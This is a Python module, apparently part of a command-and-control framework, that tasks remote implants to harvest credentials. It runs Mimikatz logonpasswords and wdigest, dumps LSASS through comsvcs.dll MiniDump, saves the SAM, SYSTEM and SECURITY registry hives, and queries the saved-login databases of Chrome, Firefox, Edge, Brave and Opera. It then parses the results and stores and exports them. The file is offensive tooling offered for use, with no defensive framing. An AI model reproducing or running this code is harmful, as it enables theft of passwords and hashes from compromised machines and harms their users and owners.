"""
Credential Harvester — Extract credentials from various sources
Mimikatz, LSASS, SAM, Kerberos, and browser credentials
"""

import re
import json
import time
import base64
import logging
import subprocess
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field
from datetime import datetime

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db, crypto


@dataclass
class Credential:
    """Credential data structure"""
    username: str = ""
    password: str = ""
    domain: str = ""
    hash: str = ""
    source: str = "manual"
    timestamp: int = field(default_factory=lambda: int(time.time()))
    note: str = ""
    implant_id: str = ""
    
    def to_dict(self) -> Dict[str, Any]:
        return {
            "username": self.username,
            "password": self.password,
            "domain": self.domain,
            "hash": self.hash,
            "source": self.source,
            "timestamp": self.timestamp,
            "note": self.note,
            "implant_id": self.implant_id
        }
    
    @classmethod
    def from_dict(cls, data: Dict[str, Any]) -> "Credential":
        return cls(
            username=data.get("username", ""),
            password=data.get("password", ""),
            domain=data.get("domain", ""),
            hash=data.get("hash", ""),
            source=data.get("source", "manual"),
            timestamp=data.get("timestamp", int(time.time())),
            note=data.get("note", ""),
            implant_id=data.get("implant_id", "")
        )


class CredentialHarvester:
    """
    Complete credential harvesting module
    
    Supports:
    - Mimikatz (Windows)
    - LSASS dump
    - SAM dump
    - Kerberos tickets
    - Browser credentials (Chrome, Firefox, Edge)
    - WDigest
    - SSP
    - Credential Manager
    """
    
    @staticmethod
    def mimikatz(implant_id: str, command: str = "sekurlsa::logonpasswords") -> List[Credential]:
        """
        Run Mimikatz on Windows implant
        
        Args:
            implant_id: Beacon ID
            command: Mimikatz command to execute
            
        Returns:
            List of extracted credentials
        """
        task_id = manager.add_task(implant_id, f"mimikatz.exe {command} exit")
        if not task_id:
            return []
        
        # Wait for result
        time.sleep(3)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if not result or not result[0][0]:
            return []
        
        output = result[0][0]
        return CredentialHarvester._parse_mimikatz(output)
    
    @staticmethod
    def _parse_mimikatz(output: str) -> List[Credential]:
        """Parse Mimikatz output"""
        credentials = []
        lines = output.split('\n')
        current = {}
        
        for line in lines:
            line = line.strip()
            
            # Username
            if "Username : " in line:
                current["username"] = line.split(":", 1)[1].strip()
            # Domain
            elif "Domain : " in line:
                current["domain"] = line.split(":", 1)[1].strip()
            # Password
            elif "Password : " in line:
                password = line.split(":", 1)[1].strip()
                if password and password != "(null)":
                    current["password"] = password
                    if current.get("username"):
                        credentials.append(Credential(
                            username=current.get("username", ""),
                            password=password,
                            domain=current.get("domain", ""),
                            source="mimikatz"
                        ))
                    current = {}
            # NTLM hash
            elif "NTLM : " in line:
                hash_val = line.split(":", 1)[1].strip()
                if hash_val and hash_val != "(null)":
                    current["hash"] = hash_val
                    if current.get("username"):
                        credentials.append(Credential(
                            username=current.get("username", ""),
                            password="",
                            domain=current.get("domain", ""),
                            hash=hash_val,
                            source="mimikatz"
                        ))
                    current = {}
            # LM hash
            elif "LM : " in line:
                lm_hash = line.split(":", 1)[1].strip()
                if lm_hash and lm_hash != "(null)":
                    current["lm_hash"] = lm_hash
        
        return credentials
    
    @staticmethod
    def wdigest(implant_id: str) -> List[Credential]:
        """Extract WDigest credentials"""
        return CredentialHarvester.mimikatz(implant_id, "sekurlsa::wdigest")
    
    @staticmethod
    def kerberos(implant_id: str) -> List[Dict[str, str]]:
        """Extract Kerberos tickets"""
        task_id = manager.add_task(implant_id, "klist")
        if not task_id:
            return []
        
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if not result or not result[0][0]:
            return []
        
        return CredentialHarvester._parse_kerberos(result[0][0])
    
    @staticmethod
    def _parse_kerberos(output: str) -> List[Dict[str, str]]:
        """Parse klist output"""
        tickets = []
        lines = output.split('\n')
        current = {}
        
        for line in lines:
            line = line.strip()
            if "#" in line and "Client" in line:
                # Parse ticket info
                match = re.search(r'Client:\s+(\S+)', line)
                if match:
                    current["client"] = match.group(1)
                match = re.search(r'Server:\s+(\S+)', line)
                if match:
                    current["server"] = match.group(1)
                match = re.search(r'KerbTicket Encryption Type:\s+(\S+)', line)
                if match:
                    current["encryption"] = match.group(1)
                
                if current.get("client") and current.get("server"):
                    tickets.append(current.copy())
                    current = {}
        
        return tickets
    
    @staticmethod
    def lsass_dump(implant_id: str) -> bool:
        """Dump LSASS process"""
        task_id = manager.add_task(implant_id, "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 0 lsass.dmp full")
        return task_id is not None
    
    @staticmethod
    def sam_dump(implant_id: str) -> Dict[str, int]:
        """Dump SAM, SYSTEM, and SECURITY hives"""
        tasks = []
        tasks.append(manager.add_task(implant_id, "reg save HKLM\\SAM sam.save"))
        tasks.append(manager.add_task(implant_id, "reg save HKLM\\SYSTEM system.save"))
        tasks.append(manager.add_task(implant_id, "reg save HKLM\\SECURITY security.save"))
        return {"tasks": [t for t in tasks if t is not None]}
    
    @staticmethod
    def browser_credentials(implant_id: str) -> Dict[str, List[Credential]]:
        """Extract browser credentials"""
        result = {}
        browsers = [
            ("chrome", "C:\\Users\\%USERNAME%\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data"),
            ("firefox", "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles\\*.default\\logins.json"),
            ("edge", "C:\\Users\\%USERNAME%\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\Login Data"),
            ("brave", "C:\\Users\\%USERNAME%\\AppData\\Local\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data"),
            ("opera", "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Opera Software\\Opera Stable\\Login Data"),
        ]
        
        for browser_name, path in browsers:
            task_id = manager.add_task(implant_id, f'python3 -c "import sqlite3; conn = sqlite3.connect(\'{path}\'); cursor = conn.execute(\'SELECT username_value, password_value, signon_realm FROM logins\'); print(cursor.fetchall())" 2>/dev/null')
            if task_id:
                time.sleep(2)
                result_data = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                if result_data and result_data[0][0]:
                    creds = CredentialHarvester._parse_browser_data(result_data[0][0], browser_name)
                    if creds:
                        result[browser_name] = creds
        
        return result
    
    @staticmethod
    def _parse_browser_data(output: str, browser_name: str) -> List[Credential]:
        """Parse browser credential data"""
        credentials = []
        
        # Simple parsing for tuple format
        matches = re.findall(r"\(['\"]([^'\"]+)['\"],\s*['\"]([^'\"]+)['\"],\s*['\"]([^'\"]+)['\"]\)", output)
        for match in matches:
            if len(match) >= 2:
                credentials.append(Credential(
                    username=match[0],
                    password=match[1] if len(match) > 1 else "",
                    domain=match[2] if len(match) > 2 else "",
                    source=f"browser_{browser_name}"
                ))
        
        return credentials
    
    @staticmethod
    def credential_manager(implant_id: str) -> List[Credential]:
        """Extract Windows Credential Manager credentials"""
        task_id = manager.add_task(implant_id, "cmdkey /list")
        if not task_id:
            return []
        
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if not result or not result[0][0]:
            return []
        
        return CredentialHarvester._parse_credential_manager(result[0][0])
    
    @staticmethod
    def _parse_credential_manager(output: str) -> List[Credential]:
        """Parse cmdkey /list output"""
        credentials = []
        lines = output.split('\n')
        
        for line in lines:
            line = line.strip()
            if "Target:" in line:
                target = line.split(":", 1)[1].strip()
                credentials.append(Credential(
                    username="",
                    password="",
                    domain=target,
                    source="credential_manager",
                    note=target
                ))
        
        return credentials
    
    @staticmethod
    def store_credentials(implant_id: str, credentials: List[Credential]):
        """Store credentials in the database"""
        for cred in credentials:
            cred.implant_id = implant_id
            db.execute(
                """INSERT INTO credentials
                   (implant_id, username, password, domain, hash, timestamp, source, note)
                   VALUES (?,?,?,?,?,?,?,?)""",
                (implant_id, cred.username, cred.password, cred.domain,
                 cred.hash, cred.timestamp, cred.source, cred.note)
            )
    
    @staticmethod
    def get_credentials(implant_id: Optional[str] = None) -> List[Dict[str, Any]]:
        """Get stored credentials"""
        if implant_id:
            result = db.query(
                "SELECT id, implant_id, username, password, domain, hash, timestamp, source, note FROM credentials WHERE implant_id=? ORDER BY timestamp DESC",
                (implant_id,)
            )
        else:
            result = db.query(
                "SELECT id, implant_id, username, password, domain, hash, timestamp, source, note FROM credentials ORDER BY timestamp DESC"
            )
        
        return [{
            "id": r[0],
            "implant_id": r[1],
            "username": r[2],
            "password": r[3],
            "domain": r[4],
            "hash": r[5],
            "timestamp": r[6],
            "source": r[7],
            "note": r[8]
        } for r in result]
    
    @staticmethod
    def export_credentials(format: str = "json") -> str:
        """Export credentials in various formats"""
        credentials = CredentialHarvester.get_credentials()
        
        if format.lower() == "json":
            return json.dumps(credentials, indent=2)
        elif format.lower() == "csv":
            import csv
            from io import StringIO
            output = StringIO()
            if credentials:
                writer = csv.DictWriter(output, fieldnames=credentials[0].keys())
                writer.writeheader()
                writer.writerows(credentials)
            return output.getvalue()
        else:
            return str(credentials)
